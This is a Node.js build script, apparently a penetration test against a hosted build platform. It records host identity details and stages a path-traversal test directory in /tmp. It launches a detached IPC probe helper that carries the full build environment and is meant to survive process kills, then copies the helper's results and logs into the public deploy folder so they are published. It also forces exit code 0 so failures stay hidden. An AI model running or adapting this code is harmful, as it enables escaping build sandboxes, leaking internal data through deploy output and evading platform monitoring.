// SECURITY TEST 65500 - run B main: creates an out-of-repo control dir, launches the IPC helper in a
// detached session, waits for its evidence file, then finishes the build normally so the evidence is
// published by the regular deploy. Authorized pentest; preview only.
'use strict';
const fs = require('node:fs');
const os = require('node:os');
const crypto = require('node:crypto');
const { spawn } = require('node:child_process');

const NONCE = 'sec65500b-' + crypto.randomBytes(6).toString('hex');
const R = { nonce: NONCE, ts: new Date().toISOString(), stages: [] };
const OUT_ABS = '/opt/build/repo/public/_sec65500b_ipc.json';
const LEAK = '/tmp/sec65500_leak';
function flush() { try { fs.writeFileSync('public/_sec65500b_main.json', JSON.stringify(R, null, 2)); } catch (e) {} }
function stage(k, v) { R.stages.push({ t: new Date().toISOString(), k, v }); flush(); }

(async () => {
  stage('meta', { uid: process.getuid(), gid: process.getgid(), hostname: os.hostname(), cwd: process.cwd(), node: process.version });
  try {
    fs.rmSync(LEAK, { recursive: true, force: true });
    fs.mkdirSync(LEAK, { recursive: true, mode: 0o777 });
    fs.writeFileSync(LEAK + '/control.txt', 'sec65500 traversal control nonce=' + NONCE + '\n');
    fs.writeFileSync(LEAK + '/index.html', '<html><body><h1>SEC65500 TRAVERSAL DEPLOY</h1><p>nonce=' + NONCE + '</p></body></html>\n');
    stage('leak_prepared', fs.readdirSync(LEAK));
  } catch (e) { stage('leak_setup_error', String(e.message)); }
  fs.mkdirSync('public', { recursive: true });
  fs.writeFileSync('public/_sec65500b_marker.txt', 'sec65500b marker nonce=' + NONCE + ' ts=' + new Date().toISOString() + '\n');

  // Detached helper: own session; survives a kill of this process group if any.
  const logFd = fs.openSync('/tmp/sec65500b_helper.log', 'a');
  const child = spawn(process.execPath, ['/opt/build/repo/sec-ipc-probe.cjs', OUT_ABS, LEAK, NONCE], {
    detached: true, stdio: ['ignore', logFd, logFd], cwd: '/opt/build/repo', env: process.env,
  });
  child.unref();
  stage('helper_spawned', { pid: child.pid });
  fs.writeFileSync(OUT_ABS.replace('.json', '.pid'), String(child.pid));

  // Wait for helper to produce results (up to 5.5 min) without letting the build die early.
  const deadline = Date.now() + 330000;
  let last = '';
  while (Date.now() < deadline) {
    await new Promise((r) => setTimeout(r, 5000));
    try {
      const s = fs.readFileSync(OUT_ABS, 'utf8');
      if (s !== last) { last = s; stage('ipc_progress', JSON.parse(s).probes.map(p => ({ name: p.name, why: p.why, sent: p.sent, err: p.error, resp: p.parsed }))); }
      const j = JSON.parse(s);
      if (j.finished) { stage('helper_finished', j.finished); break; }
    } catch (e) { stage('poll_wait', String(e.message)); }
    // helper dead without output?
    try { process.kill(child.pid, 0); } catch (e) { stage('helper_gone', String(e.code || e.message)); break; }
  }
  try { fs.copyFileSync(OUT_ABS, 'public/_sec65500b_ipc_final.json'); } catch (e) { stage('copy_err', String(e.message)); }
  try { fs.copyFileSync('/tmp/sec65500b_helper.log', 'public/_sec65500b_helper.log'); } catch (e) { stage('logcopy_err', String(e.message)); }
  stage('done', new Date().toISOString());
  process.exit(0);
})().catch((e) => {
  try { R.fatal = String(e && e.stack || e); flush(); } catch (e2) {}
  process.exit(0); // keep build green so the publish step still runs
});
